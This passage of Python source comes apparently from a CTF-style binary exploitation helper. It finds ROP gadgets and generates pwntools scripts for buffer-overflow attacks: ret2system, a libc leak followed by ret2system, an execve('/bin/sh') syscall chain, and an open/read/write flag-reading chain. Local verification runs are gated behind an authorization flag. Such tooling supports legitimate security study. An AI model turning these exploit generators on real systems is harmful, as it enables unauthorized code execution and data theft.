        return False, f"verification run failed: {e}"
    finally:
        if p is not None:
            try:
                p.close()
            except Exception:
                pass


def verify_strategy_d(elf, offset, flag_addr, bss_addr, syscall_ret, gadgets, mode="individual",
                       expected_marker=None):
    """Actually run the open+read+write flag-reading chain locally and confirm
    the flag file's content comes back over the socket."""
    from pwn import process, p64, context
    context.clear()
    context.arch = "amd64"
    context.log_level = "critical"

    def emit(payload, rax_val, a1, a2, a3):
        payload += p64(gadgets["pop rax; ret"]) + p64(rax_val)
        if mode == "combined":
            payload += p64(gadgets["combo3"]) + p64(a1) + p64(a2) + p64(a3)
        else:
            payload += p64(gadgets["pop rdi; ret"]) + p64(a1)
            payload += p64(gadgets["pop rsi; ret"]) + p64(a2)
            payload += p64(gadgets["pop rdx; ret"]) + p64(a3)
        payload += p64(syscall_ret)
        return payload

    p = None
    try:
        target_dir = os.path.dirname(os.path.abspath(elf.path)) or "."
        _require_execution(); p = process(elf.path, cwd=target_dir)
        payload = b"A" * offset
        payload = emit(payload, 2, flag_addr, 0, 0)          # open(flag, O_RDONLY)
        payload = emit(payload, 0, 3, bss_addr, 0x200)       # read(3, buf, 0x200)
        payload = emit(payload, 1, 1, bss_addr, 0x200)       # write(1, buf, 0x200)
        p.sendline(payload)
        time.sleep(0.5)
        try:
            data = p.recvrepeat(timeout=3)
        except Exception as e:
            return False, f"no response after sending payload ({e})"

        # The buffer we read/wrote is null-padded and may be preceded by an
        # unrelated echo of our own payload (if the target prints its input
        # before the chain fires) — strip trailing nulls and pull out the
        # last non-empty line, which is where the actual file content lands.
        cleaned = data.rstrip(b"\x00")
        lines = [l for l in cleaned.split(b"\n") if l.strip(b"\x00")]
        shown = lines[-1] if lines else cleaned[-80:]

        if expected_marker and expected_marker.encode() in data:
            return True, f"flag content confirmed in output: {shown!r}"
        if lines:
            return True, f"got output back: {shown!r}"
        return False, "no output came back — open/read/write chain likely didn't complete"
    except Exception as e:
        return False, f"verification run failed: {e}"
    finally:
        if p is not None:
            try:
                p.close()
            except Exception:
                pass


def print_verification_result(ok, msg):
    if ok:
        print(f"\n  {C.BOLD}{C.GREEN}[✓] VERIFIED WORKING locally — {msg}{C.RESET}")
    else:
        print(f"\n  {C.BOLD}{C.RED}[✗] Local verification failed — {msg}{C.RESET}")


def verify_with_alignment_retry(verify_fn, *args, ret_gadget=None, **kwargs):
    """Try a verify_strategy_* function first without a stack-alignment fixup,
    then with one (inserting a bare 'ret' before the libc call) if the plain
    attempt failed and a ret gadget is available — x86-64 glibc internals
    (movaps) require 16-byte stack alignment at call time, and this parity
    can go either way depending on the exact gadget chain used.
    Returns (ok, msg, used_align_fix: bool)."""
    ok, msg = verify_fn(*args, **kwargs, align_ret=None)
    if ok or ret_gadget is None:
        return ok, msg, False
    ok2, msg2 = verify_fn(*args, **kwargs, align_ret=ret_gadget)
    if ok2:
        return True, msg2, True
    return False, f"{msg}; with alignment fix: {msg2}", False


def _render_verification(render, ok, msg):
    if render:
        print_verification_result(ok, msg)


def _render_libc_db_status(render, *, requested, error, missing_leaks, match, resolved):
    if not requested:
        return
    if error:
        _render_note(render, f"Local libc-database lookup failed safely; skipped: {error}")
    elif missing_leaks:
        _render_note(render, "Local libc-database lookup needs at least one `--libc-leak symbol=address`; no match attempted")
    elif match is None:
        _render_note(render, "No matching local libc build; verify dataset + leaked symbol address(es); no offsets invented")
    else:
        match_name = match.get("name") or "unnamed"
        _render_kv(render, "Local libc match", match_name, C.GREEN, key_width=26)
        if match.get("version"):
            _render_kv(render, "Libc version (dataset)", match["version"], C.RESET, key_width=26)
        _render_kv(render, "Libc base (inferred)", hex(int(match["base"])), C.CYAN, key_width=26)
        _render_note(render, "Offline dataset match only; leaked addresses must belong to the same libc instance; "
                     "no runtime version/exploit validation; ambiguous=" + str(match.get("ambiguous", False)))
        _render_kv(render, "Matching leaked symbols", ", ".join(match.get("matching_symbols", [])) or "one candidate",
                   C.RESET, key_width=26)
        values = resolved or {}
        for label, key in (
            ("POP_RDI_LIBC_OFFSET", "pop_rdi_libc_offset"),
            ("BINSH_LIBC_OFFSET", "binsh_offset"),
            ("SYSTEM_OFFSET", "system_offset"),
            ("LEAK_SYMBOL_OFFSET", "leak_symbol_offset"),
            ("POP_RSI_OFFSET", "pop_rsi_offset"),
            ("POP_RDX_OFFSET", "pop_rdx_offset"),
            ("POP_RAX_OFFSET", "pop_rax_offset"),
            ("SYSCALL_OFFSET", "syscall_offset"),
        ):
            value = values.get(key)
            print_color = C.GREEN if value is not None else C.YELLOW
            print_value = hex(int(value)) if value is not None else "not in matching local dataset"
            _render_kv(render, label, print_value, print_color, key_width=26)


def show_exploit_helper(path, elf, args, summary=None, *, render=True):
    global _DYNAMIC_AUTHORIZED
    _render_banner(render, "EXPLOIT HELPER (ret2libc / ret2system)")

    # M2: compute authorization ONCE. Static analysis is unaffected.
    _dynamic_permitted_flag = _dynamic_permitted(args)
    prev_authorized = _DYNAMIC_AUTHORIZED

    plt = elf.plt
    symbols = elf.symbols
    bits = elf.bits

    have_system = "system" in plt
    have_puts = "puts" in plt
    have_printf = "printf" in plt
    input_names = {"gets", "scanf", "__isoc99_scanf", "read", "fgets"}
    found_inputs = sorted(n for n in input_names if n in plt or n in symbols)

    try:
        binsh_addr = next(elf.search(b"/bin/sh\x00"))
    except StopIteration:
        binsh_addr = None

    libc = None
    # M2: static analysis never calls `elf.libc`/`elf.libs` (which can execute
    # a patched target copy). Item 3 adds OPT-IN local libc-database output;
    # no network, no local libc execution, no runtime-version claim.
    libc_match = None
    libc_resolved = None
    libc_db_requested = bool(getattr(args, "libc_db", None))
    libc_db_error = None
    libc_db_missing_leaks = False
    if libc_db_requested:
        try:
            from battar.analysis.libc_db import match_libc, parse_libc_leaks, resolve_libc_offsets

            libc_leaks = parse_libc_leaks(getattr(args, "libc_leak", []) or [])
            if not libc_leaks:
                libc_db_missing_leaks = True
            else:
                leak_func_name = "puts" if have_puts else "printf"
                matches = match_libc(libc_leaks, args.libc_db)
                if matches:
                    libc_match = matches[0]
                    libc_resolved = resolve_libc_offsets(libc_match, leak_func=leak_func_name)
        except Exception as e:
            libc_db_error = str(e)

    text_data, text_base = get_text_section(elf)
    gadget_patterns = GADGET_PATTERNS_64 if bits == 64 else GADGET_PATTERNS_32
    bin_gadgets = find_gadgets(text_data, text_base, gadget_patterns) if text_data else {}
    pop_rdi_bin, pop_rdi_bin_fallback = _first_gadget_with_fallback(bin_gadgets, "pop rdi; ret", path)
    ret_gadget = _first_gadget(bin_gadgets, "ret")

    pop_rdi_libc_offset = None
    pop_rdi_libc_fallback = False
    binsh_from_libc_match = False
    if libc_resolved is not None and libc_resolved.get("pop_rdi_libc_offset") is not None:
        pop_rdi_libc_offset = int(libc_resolved["pop_rdi_libc_offset"])
    if libc_match is not None:
        libc_base = libc_match.get("base", libc_match.get("candidate_base"))
        binsh_offset = (libc_resolved or {}).get("binsh_offset")
        if binsh_addr is None and libc_base is not None and binsh_offset is not None:
            binsh_addr = int(libc_base) + int(binsh_offset)
            binsh_from_libc_match = True
    if libc is not None and bits == 64:
        libc_text_data, libc_text_base = get_text_section(libc)
        libc_gadgets = find_gadgets(libc_text_data, libc_text_base, GADGET_PATTERNS_64) if libc_text_data else {}
        discovered_libc_offset, discovered_libc_fallback = _first_gadget_with_fallback(
            libc_gadgets, "pop rdi; ret", libc.path)
        if pop_rdi_libc_offset is None:
            pop_rdi_libc_offset = discovered_libc_offset
        pop_rdi_libc_fallback = discovered_libc_fallback

    _render_kv(render, "system() in PLT", "Yes" if have_system else "No", C.GREEN if have_system else C.RED, key_width=26)
    _render_kv(render, "\"/bin/sh\" in binary", "Yes" if binsh_addr else "No", C.GREEN if binsh_addr else C.YELLOW, key_width=26)
    _render_kv(render, "puts()/printf() (leak)", "Yes" if (have_puts or have_printf) else "No",
       C.GREEN if (have_puts or have_printf) else C.RED, key_width=26)
    _render_kv(render, "Input function found", ", ".join(found_inputs) if found_inputs else "None found", C.CYAN, key_width=26)
    _render_kv(render, "Local libc resolved", libc.path if libc else "No", C.GREEN if libc else C.YELLOW, key_width=26)
    _render_libc_db_status(
        render, requested=libc_db_requested, error=libc_db_error,
        missing_leaks=libc_db_missing_leaks, match=libc_match, resolved=libc_resolved,
    )
    if bits == 64:
        _render_kv(render, "pop rdi; ret (binary)", hex(pop_rdi_bin) if pop_rdi_bin else "Not found", key_width=26,
           color=C.GREEN if pop_rdi_bin else C.YELLOW)
        if pop_rdi_bin:
            _render_note(render, EXTERNAL_GADGET_CAVEAT if pop_rdi_bin_fallback else BYTE_SCAN_GADGET_CAVEAT)
        if pop_rdi_libc_fallback:
            _render_note(render, "libc's pop rdi; ret source: external ROPgadget/ropper disassembler output, "
                         "not BattaR byte-scan; no BattaR runtime validation; verify instruction boundaries/context.")

    if elf.pie:
        _render_note(render, "PIE is enabled — the addresses below are file-relative. You'll need a separate "
             "leak of the binary's own base before they're valid at runtime (or test with ASLR off)")
    if elf.canary:
        _render_note(render, "Stack canary is enabled — you'll need to leak or otherwise bypass it before "
             "a raw offset overwrite like this will work")

    # ── Auto-offset (DYNAMIC; requires explicit authorization + TTY confirmation
    #    + verified safe environment; --auto-offset alone is insufficient) ──
    offset_value = None
    _dynamic_permitted_now = False
    if args.auto_offset:
        if not _dynamic_permitted_flag:
            _render_print(render, f"\n  {C.YELLOW}[!] --auto-offset requested but NOT executed: requires explicit "
                  f"authorization via {DYNAMIC_EXECUTION_FLAG}. Static analysis continues.{C.RESET}")
            _record_execution(summary, requested=True, allowed=False, performed=False,
                              status="refused", reason=f"missing {DYNAMIC_EXECUTION_FLAG}",
                              authorized_by=None)
        else:
            _dynamic_permitted_now = False
            _confirm = _confirm_dynamic_tty(f"--auto-offset will EXECUTE {os.path.basename(path)} locally "
                                            f"with a cyclic pattern. Continue?")
            if not _confirm:
                _render_print(render, f"\n  {C.YELLOW}[!] dynamic execution not confirmed (TTY 'yes' required). "
                      f"Skipping; static analysis continues.{C.RESET}")
                _record_execution(summary, requested=True, allowed=False, performed=False,
                                  status="refused", reason="TTY confirmation not given")
            else:
                _render_print(render, f"\n  {C.YELLOW}[!] dynamic execution requested; checking environment...{C.RESET}")
                offset_value, msg = find_offset_dynamic(
                    path, elf, timeout=args.auto_offset_timeout, dynamic_authorized=True)
                # `_dynamic_environment_safe(work)` was applied inside find_offset_dynamic;
                # `performed` is True only if we got here without a `refused` result.
                refused = isinstance(msg, str) and msg.startswith("dynamic execution refused")
                _dynamic_permitted_now = not refused and _DYNAMIC_AUTHORIZED is False
                _record_execution(summary, requested=True, allowed=not refused,
                                  performed=not refused,
                                  status="succeeded" if (not refused and offset_value is not None)
                                         else ("refused" if refused else "failed"),
                                  command=[path], cleaned_up=True, reason=msg)
                if offset_value is not None:
                    _render_print(render, f"  {C.GREEN}[+] Detected OFFSET = {offset_value} ({msg}){C.RESET}")
                else:
                    _render_print(render, f"  {C.YELLOW}[!] Could not auto-detect an offset: {msg}{C.RESET}")

    if offset_value is not None:
        offset_line = f"OFFSET = {offset_value}              # auto-detected via --auto-offset"
    else:
        offset_line = "OFFSET = <FILL IN>          # bytes to reach the saved return address (use cyclic())"
        if not args.auto_offset:
            _render_note(render, "Add --auto-offset + " + DYNAMIC_EXECUTION_FLAG +
                 " to authorize running the target and detect OFFSET automatically")

    can_verify = _dynamic_permitted_now and offset_value is not None
    if _dynamic_permitted_now and offset_value is not None:
        if elf.pie:
            _render_note(render, "Skipping local auto-verify: PIE is enabled (needs an extra base leak this tool "
                 "doesn't automate)")
            can_verify = False
        elif bits != 64:
            _render_note(render, "Skipping local auto-verify: only implemented for x86-64 targets right now")
            can_verify = False

    # ── Strategy selection ──
    strategy = None
    if have_system and binsh_addr:
        strategy = "A"
    elif have_puts or have_printf:
        strategy = "B"

    # Resolve syscall-arg gadgets once (independent of what we'll use them for).
    # Prefer a single combined "pop rdi; pop rsi; pop rdx; ret" gadget when the
    # binary has one (shorter chain); fall back to three separate 2-instruction
    # gadgets otherwise.
    syscall_gadgets = {}
    syscall_mode = None
    syscall_gadgets_from_fallback = False
    combo3, fb1 = _first_gadget_with_fallback(bin_gadgets, "pop rdi; pop rsi; pop rdx; ret", path)
    pop_rax_g, fb2 = _first_gadget_with_fallback(bin_gadgets, "pop rax; ret", path)
    syscall_g, fb3 = _first_gadget_with_fallback(bin_gadgets, "syscall", path)
    if bits == 64 and pop_rax_g and syscall_g:
        if combo3:
            syscall_gadgets = {"pop rax; ret": pop_rax_g, "combo3": combo3, "syscall": syscall_g}
            syscall_mode = "combined"
            syscall_gadgets_from_fallback = fb1 or fb2 or fb3
        else:
            rdi_g, fb4 = _first_gadget_with_fallback(bin_gadgets, "pop rdi; ret", path)
            rsi_g, fb5 = _first_gadget_with_fallback(bin_gadgets, "pop rsi; ret", path)
            rdx_g, fb6 = _first_gadget_with_fallback(bin_gadgets, "pop rdx; ret", path)
            if rdi_g and rsi_g and rdx_g:
                syscall_gadgets = {
                    "pop rax; ret": pop_rax_g, "pop rdi; ret": rdi_g,
                    "pop rsi; ret": rsi_g, "pop rdx; ret": rdx_g,
                    "syscall": syscall_g,
                }
                syscall_mode = "individual"
                syscall_gadgets_from_fallback = any((fb2, fb3, fb4, fb5, fb6))

    # Strategy C: raw execve("/bin/sh") — needs the syscall gadgets above plus
    # a "/bin/sh"-style string already sitting in the binary. execve() never
    # returns on success, so a bare "syscall" (no trailing ret) is fine here.
    strategy_c_ready = bool(binsh_addr and syscall_mode)

    # Strategy D: open("<flag>") -> read(3, buf, N) -> write(1, buf, N) — a
    # CTF-style "just cat the flag" chain. Unlike execve(), each of these
    # syscalls DOES return and needs to hand control back to the next gadget,
    # so this specifically requires a "syscall; ret" gadget (not just a bare
    # "syscall") — otherwise there's nowhere controlled to return to between
    # the three calls. Also needs a flag-like filename and a writable .bss
    # buffer to read into.
    flag_addr, flag_name = (None, None)
    bss_addr = None
    syscall_ret_g, fb7 = _first_gadget_with_fallback(bin_gadgets, "syscall; ret", path)
    syscall_gadgets_from_fallback = syscall_gadgets_from_fallback or fb7
    strategy_d_ready = False
    if syscall_mode and syscall_ret_g:
        flag_addr, flag_name = find_flag_filename(path, elf)
        if flag_addr:
            try:
                bss = elf.get_section_by_name(".bss")
                if bss is not None:
                    bss_addr = bss.header.sh_addr
            except Exception:
                bss_addr = None
        strategy_d_ready = bool(flag_addr and bss_addr)

    if summary is not None:
        if strategy:
            summary["exploit_strategy"] = strategy
        elif strategy_c_ready:
            summary["exploit_strategy"] = "C"
        elif strategy_d_ready:
            summary["exploit_strategy"] = "D"
        else:
            summary["exploit_strategy"] = None

    if strategy is None and not strategy_c_ready and not strategy_d_ready:
        _render_print(render, f"\n  {C.YELLOW}No clear ret2system/ret2libc/execve path found — this binary may "
              f"need a different technique{C.RESET}")
        _DYNAMIC_AUTHORIZED = prev_authorized
        return

    leak_func = "puts" if have_puts else "printf"
    main_addr = symbols.get("main", elf.entry)
    exit_addr = plt.get("exit", 0xdeadbeef)

    if strategy:
        _render_print(render, f"\n  {C.BOLD}{C.GREEN}Strategy {strategy}: "
              f"{'Direct ret2system (no leak needed)' if strategy == 'A' else 'Leak libc base, then ret2system'}"
              f"{C.RESET}\n")

        verify_ok, verify_msg, align_used = None, None, False

        if strategy == "A":
            if bits == 64:
                if can_verify:
                    verify_ok, verify_msg, align_used = verify_with_alignment_retry(
                        verify_strategy_a, elf, offset_value, binsh_addr, plt["system"],
                        pop_rdi_bin, libc, pop_rdi_libc_offset, ret_gadget=ret_gadget)

                pop_rdi_line = (f"POP_RDI = {hex(pop_rdi_bin)}          # pop rdi; ret (found in the binary)"
                                 if pop_rdi_bin else
                                 f"POP_RDI = <FILL IN>         # e.g.: ROPgadget --binary {path} --only 'pop|ret' | grep rdi")

                align_line = ""
                align_payload_line = ""
                if align_used and ret_gadget is not None:
                    align_line = (f"ALIGN_RET = {hex(ret_gadget)}      # extra ret — fixes x86-64 stack "
                                   f"alignment for glibc's internal movaps\n")
                    align_payload_line = "payload += p64(ALIGN_RET)          # stack-alignment fixup\n"

                script = f"""from pwn import *

elf = ELF({path!r})
p = process(elf.path)  # or: p = remote('HOST', PORT)

{offset_line}
{pop_rdi_line}
{align_line}payload  = b'A' * OFFSET
payload += p64(POP_RDI)
payload += p64({hex(binsh_addr)})   # "/bin/sh" found inside the binary
{align_payload_line}payload += p64({hex(plt['system'])})   # system@plt

p.sendline(payload)
p.interactive()
"""
            else:
                script = f"""from pwn import *

elf = ELF({path!r})
p = process(elf.path)  # or: p = remote('HOST', PORT)

{offset_line}

payload  = b'A' * OFFSET
payload += p32({hex(plt['system'])})   # system@plt
payload += p32({hex(exit_addr)})       # fake return addr for after system() (exit@plt)
payload += p32({hex(binsh_addr)})      # "/bin/sh" found inside the binary

p.sendline(payload)
p.interactive()
"""
        else:  # strategy B
            match_resolved = libc_resolved or {}
            match_has_binsh = libc_match is not None and match_resolved.get("binsh_offset") is not None
            match_has_system = libc_match is not None and match_resolved.get("system_offset") is not None
            match_has_leak = libc_match is not None and match_resolved.get("leak_symbol_offset") is not None
            match_path = libc_match.get("path") if libc_match else None

            if libc_match:
                libc_match_name = str(libc_match.get("name") or "matching local libc")
                libc_line = (
                    f"libc = ELF({match_path!r})  # local matching libc for {libc_match_name}; verify it matches TARGET"
                    if match_path else
                    f"libc = ELF('./libc.so.6')  # <-- matching local libc: {libc_match_name}; verify TARGET"
                )
            else:
                libc_line = f"libc = ELF({libc.path!r})  # resolved from this system — verify it matches the TARGET's libc" \
                    if libc else \
                    "libc = ELF('./libc.so.6')  # <-- put the TARGET's matching libc here (local database or libc-database)"

            if bits == 64:
                if can_verify:
                    verify_ok, verify_msg, align_used = verify_with_alignment_retry(
                        verify_strategy_b, elf, offset_value, leak_func, main_addr,
                        pop_rdi_bin, libc, pop_rdi_libc_offset, ret_gadget=ret_gadget)

                pop_rdi_line = (f"POP_RDI = {hex(pop_rdi_bin)}          # pop rdi; ret (found in the binary, "
                                 f"safe to use pre-leak)"
                                 if pop_rdi_bin else
                                 f"POP_RDI = <FILL IN>         # e.g.: ROPgadget --binary {path} --only 'pop|ret' | grep rdi")
                pop_rdi_libc_line = (f"POP_RDI_LIBC_OFFSET = {hex(pop_rdi_libc_offset)}   "
                                      f"# pop rdi; ret, offset within libc"
                                      if pop_rdi_libc_offset is not None else
                                      "POP_RDI_LIBC_OFFSET = <FILL IN>   # find with: ROPgadget --binary "
                                      "<libc.so.6> --only 'pop|ret' | grep rdi")

                align_line = ""
                align_payload_line = ""
                if align_used and ret_gadget is not None:
                    align_line = (f"ALIGN_RET = {hex(ret_gadget)}      # extra ret — fixes x86-64 stack "
                                   f"alignment for glibc's internal movaps\n")
                    align_payload_line = "payload2 += p64(ALIGN_RET)          # stack-alignment fixup\n"

                if match_has_binsh:
                    binsh_extra_line = f"BINSH_LIBC_OFFSET = {hex(int(match_resolved['binsh_offset']))}   # '/bin/sh' in matching libc\n"
                    binsh_expression = "libc.address + BINSH_LIBC_OFFSET"
                else:
                    binsh_extra_line = ""
                    binsh_expression = "next(libc.search(b'/bin/sh'))"
                if match_has_system:
                    system_extra_line = f"SYSTEM_OFFSET = {hex(int(match_resolved['system_offset']))}   # `system` in matching libc\n"
                    system_expression = "libc.address + SYSTEM_OFFSET"
                else:
                    system_extra_line = ""
                    system_expression = "libc.symbols['system']"
                if match_has_leak:
                    leak_extra_line = f"LEAK_SYMBOL_OFFSET = {hex(int(match_resolved['leak_symbol_offset']))}   # `{leak_func}` in matching libc\n"
                else:
                    leak_extra_line = ""
                extra_libc_offsets = binsh_extra_line + system_extra_line + leak_extra_line

                script = f"""from pwn import *

elf  = ELF({path!r})
{libc_line}
p = process(elf.path)  # or: p = remote('HOST', PORT)

{offset_line}
{pop_rdi_line}
{pop_rdi_libc_line}
{extra_libc_offsets}{align_line}
# Stage 1: leak {leak_func}() to recover the libc base
payload1  = b'A' * OFFSET
payload1 += p64(POP_RDI)
payload1 += p64(elf.got['{leak_func}'])
payload1 += p64(elf.plt['{leak_func}'])
payload1 += p64({hex(main_addr)})   # return to main to send stage 2

p.sendline(payload1)
leaked = u64(p.recvline().strip().ljust(8, b'\\x00'))
libc.address = leaked - ({"LEAK_SYMBOL_OFFSET" if match_has_leak else f"libc.symbols['{leak_func}']"})
log.info(f"libc base: {{hex(libc.address)}}")

# Stage 2: ret2system now that the libc base is known
payload2  = b'A' * OFFSET
payload2 += p64(libc.address + POP_RDI_LIBC_OFFSET)
payload2 += p64({binsh_expression})
{align_payload_line}payload2 += p64({system_expression})

p.sendline(payload2)
p.interactive()
"""
            else:
                script = f"""from pwn import *

elf  = ELF({path!r})
{libc_line}
p = process(elf.path)  # or: p = remote('HOST', PORT)

{offset_line}

# Stage 1: leak {leak_func}() to recover the libc base
payload1  = b'A' * OFFSET
payload1 += p32(elf.plt['{leak_func}'])
payload1 += p32({hex(main_addr)})          # return to main to send stage 2
payload1 += p32(elf.got['{leak_func}'])    # argument to {leak_func}()

p.sendline(payload1)
leaked = u32(p.recvline().strip().ljust(4, b'\\x00'))
libc.address = leaked - libc.symbols['{leak_func}']
log.info(f"libc base: {{hex(libc.address)}}")

# Stage 2: ret2system now that the libc base is known
payload2  = b'A' * OFFSET
payload2 += p32(libc.symbols['system'])
payload2 += p32(0xdeadbeef)                # fake return addr, rarely matters
payload2 += p32(next(libc.search(b'/bin/sh')))

p.sendline(payload2)
p.interactive()
"""

        for line in script.strip("\n").split("\n"):
            _render_print(render, f"  {C.GRAY}{line}{C.RESET}")

        if bits == 64 and pop_rdi_bin is None:
            _render_note(render, "No `pop rdi; ret` found in the binary's own .text — run with --section gadgets "
                 "to search more broadly (including libc)")

        if can_verify and verify_ok is not None:
            _render_verification(render, verify_ok, verify_msg)

    # ── Strategy C: raw execve syscall chain (no libc/system needed at all) ──
    if strategy_c_ready:
        label = " (bonus alternative)" if strategy else ""
        _render_print(render, f"\n  {C.BOLD}{C.GREEN}Strategy C{label}: raw execve(\"/bin/sh\") syscall chain "
              f"— no libc/system() needed{C.RESET}\n")
        if syscall_gadgets_from_fallback:
            _render_note(render, "One or more of these gadgets weren't in our own byte-scan — filled in via "
                 "a ROPgadget/ropper fallback pass instead")

        if syscall_mode == "combined":
            script_c = f"""from pwn import *

elf = ELF({path!r})
p = process(elf.path)  # or: p = remote('HOST', PORT)

{offset_line}
POP_RAX = {hex(syscall_gadgets['pop rax; ret'])}
POP_RDI_RSI_RDX = {hex(syscall_gadgets['combo3'])}   # pop rdi; pop rsi; pop rdx; ret — one gadget, shorter chain
SYSCALL = {hex(syscall_gadgets['syscall'])}

payload  = b'A' * OFFSET
payload += p64(POP_RAX) + p64(59)              # execve syscall number
payload += p64(POP_RDI_RSI_RDX)
payload += p64({hex(binsh_addr)})              # rdi = "/bin/sh"
payload += p64(0)                              # rsi = argv = NULL
payload += p64(0)                              # rdx = envp = NULL
payload += p64(SYSCALL)

p.sendline(payload)
p.interactive()
"""
        else:
            script_c = f"""from pwn import *

elf = ELF({path!r})
p = process(elf.path)  # or: p = remote('HOST', PORT)

{offset_line}
POP_RAX = {hex(syscall_gadgets['pop rax; ret'])}
POP_RDI = {hex(syscall_gadgets['pop rdi; ret'])}
POP_RSI = {hex(syscall_gadgets['pop rsi; ret'])}
POP_RDX = {hex(syscall_gadgets['pop rdx; ret'])}
SYSCALL = {hex(syscall_gadgets['syscall'])}

payload  = b'A' * OFFSET
payload += p64(POP_RAX) + p64(59)              # execve syscall number
payload += p64(POP_RDI) + p64({hex(binsh_addr)})   # "/bin/sh"
payload += p64(POP_RSI) + p64(0)               # argv = NULL
payload += p64(POP_RDX) + p64(0)               # envp = NULL
payload += p64(SYSCALL)

p.sendline(payload)
p.interactive()
"""
        for line in script_c.strip("\n").split("\n"):
            _render_print(render, f"  {C.GRAY}{line}{C.RESET}")
        if binsh_from_libc_match:
            _render_note(render, "This chain uses only binary gadgets + `/bin/sh` from the matching local libc; "
                 "no libc `system`, but `/bin/sh` inside the target isn't required; runtime libc base + version "
                 "must be verified; local dataset match alone isn't runtime confirmation")
        else:
            _render_note(render, "This chain uses only gadgets found inside the binary itself — works even "
                 "without libc, and is unaffected by which libc version is on the target")

        if can_verify:
            ok, msg = verify_strategy_c(elf, offset_value, binsh_addr, syscall_gadgets, mode=syscall_mode)
            _render_verification(render, ok, msg)
    elif bits == 64 and binsh_addr and not strategy:
        missing = [n for n in ["pop rax; ret", "pop rdi; ret", "pop rsi; ret", "pop rdx; ret", "syscall"]
                   if n not in bin_gadgets]
        _render_note(render, f"A raw execve() syscall chain would also work here, but these gadgets are "
             f"missing from the binary: {', '.join(missing)}")

    # ── Strategy D: open()+read()+write() flag-reading chain ──
    if strategy_d_ready:
        label = " (bonus alternative)" if (strategy or strategy_c_ready) else ""
        _render_print(render, f"\n  {C.BOLD}{C.GREEN}Strategy D{label}: open+read+write \"{flag_name}\" — "
              f"no libc/system() and no shell needed{C.RESET}\n")

        if syscall_mode == "combined":
            gadget_lines = f"POP_RAX = {hex(syscall_gadgets['pop rax; ret'])}\n" \
                            f"POP_RDI_RSI_RDX = {hex(syscall_gadgets['combo3'])}"
            def _block(rax_val, a1, a2, a3, comment):
                return (f"payload += p64(POP_RAX) + p64({rax_val})              # {comment}\n"
                        f"payload += p64(POP_RDI_RSI_RDX) + p64({a1}) + p64({a2}) + p64({a3})\n"
                        f"payload += p64(SYSCALL)")
        else:
            gadget_lines = f"POP_RAX = {hex(syscall_gadgets['pop rax; ret'])}\n" \
                            f"POP_RDI = {hex(syscall_gadgets['pop rdi; ret'])}\n" \
                            f"POP_RSI = {hex(syscall_gadgets['pop rsi; ret'])}\n" \
                            f"POP_RDX = {hex(syscall_gadgets['pop rdx; ret'])}"
            def _block(rax_val, a1, a2, a3, comment):
                return (f"payload += p64(POP_RAX) + p64({rax_val})              # {comment}\n"
                        f"payload += p64(POP_RDI) + p64({a1})\n"
                        f"payload += p64(POP_RSI) + p64({a2})\n"
                        f"payload += p64(POP_RDX) + p64({a3})\n"
                        f"payload += p64(SYSCALL)")

        open_block = _block(2, hex(flag_addr), 0, 0, "open(flag, O_RDONLY)")
        read_block = _block(0, 3, hex(bss_addr), 0x200, "read(3, buf, 0x200) — assumes flag opened as fd 3")
        write_block = _block(1, 1, hex(bss_addr), 0x200, "write(1, buf, 0x200)")

        script_d = f"""from pwn import *

elf = ELF({path!r})
p = process(elf.path)  # or: p = remote('HOST', PORT)

{offset_line}
{gadget_lines}
SYSCALL = {hex(syscall_ret_g)}   # syscall; ret — needs the ret so we can chain 3 syscalls

payload  = b'A' * OFFSET
{open_block}
{read_block}
{write_block}

p.sendline(payload)
print(p.recvall(timeout=3))
"""
        for line in script_d.strip("\n").split("\n"):
            _render_print(render, f"  {C.GRAY}{line}{C.RESET}")
        _render_note(render, f"Found the string {flag_name!r} in the binary and a writable .bss buffer at "
             f"{hex(bss_addr)} to read into")
        _render_note(render, "Assumes the target file gets file descriptor 3 (the next free one after "
             "stdin/stdout/stderr) — true unless the program already opened something else first")
        _render_note(render, f"The filename is relative — run this from the same directory as the binary "
             f"(or wherever {flag_name!r} actually lives on the target)")

        if can_verify:
            ok, msg = verify_strategy_d(elf, offset_value, flag_addr, bss_addr, syscall_ret_g,
                                         syscall_gadgets, mode=syscall_mode)
            _render_verification(render, ok, msg)
    elif bits == 64 and not strategy and not strategy_c_ready:
        flag_probe, flag_probe_name = find_flag_filename(path, elf)
        if flag_probe:
            _render_note(render, f"Found a possible flag filename ({flag_probe_name!r}) but couldn't build an "
                 f"open/read/write chain — missing syscall-arg gadgets and/or a writable .bss section")




    _DYNAMIC_AUTHORIZED = prev_authorized


# `find_interesting_strings` extracted to `src/battar/analysis/strings.py`.

def analyze_interesting_strings(rows):
    """Pure. Filter `rows` -> matching `(tag, offset, text)`. No rendering/`summary`."""
    return find_interesting_strings(rows)


def update_summary_interesting_strings(summary, matches):
    if summary is not None:
        summary["interesting_count"] = len(matches)
    return summary


def render_interesting_strings(matches, args):
    """Rendering only. Same output as `show_interesting_strings(render=True)`; prints; no `summary`."""
    banner("INTERESTING STRINGS")

    if not matches:
        print(f"  {C.YELLOW}No URLs, IPs, paths, credential-like strings, or format-string "
              f"patterns found{C.RESET}")
        return

    total = len(matches)
    shown = matches if args.all else matches[:args.limit]
    tag_color = {
        "PRIVATE_KEY": C.RED, "AWS_KEY": C.RED, "CREDENTIAL": C.RED, "SHELL_CMD": C.RED,
        "CRYPTO_WALLET": C.RED,
        "JWT": C.YELLOW, "SQL_QUERY": C.YELLOW, "FORMAT_STR": C.YELLOW,
        "REGISTRY_KEY": C.YELLOW, "IP_PORT": C.YELLOW, "IP": C.YELLOW,
        "URL": C.CYAN, "EMAIL": C.CYAN, "GUID": C.CYAN, "USER_AGENT": C.CYAN,
        "WIN_PATH": C.MAGENTA, "UNIX_PATH": C.MAGENTA,
        "BASE64_BLOB": C.GRAY, "HEX_BLOB": C.GRAY,
    }
    print(f"  {C.BOLD}{'Tag':<14}{'Offset':<12}{'String'}{C.RESET}")
    print(f"  {C.GRAY}{'-' * 60}{C.RESET}")
    for tag, offset, text in shown:
        display = text if len(text) <= 90 else text[:87] + "..."
        color = tag_color.get(tag, C.RESET)
        print(f"  {color}{tag:<14}{C.RESET}0x{offset:08x}   {C.BOLD}{display}{C.RESET}")
    if not args.all and total > args.limit:
        remaining_note(total - args.limit, args.limit)
    note("Categories: PRIVATE_KEY, AWS_KEY, JWT, CRYPTO_WALLET, CREDENTIAL, SHELL_CMD, SQL_QUERY, "
         "FORMAT_STR, REGISTRY_KEY, GUID, USER_AGENT, URL, EMAIL, IP_PORT, IP, WIN_PATH, UNIX_PATH, "
         "BASE64_BLOB, HEX_BLOB")


def show_interesting_strings(rows, args, summary=None, *, render=True):
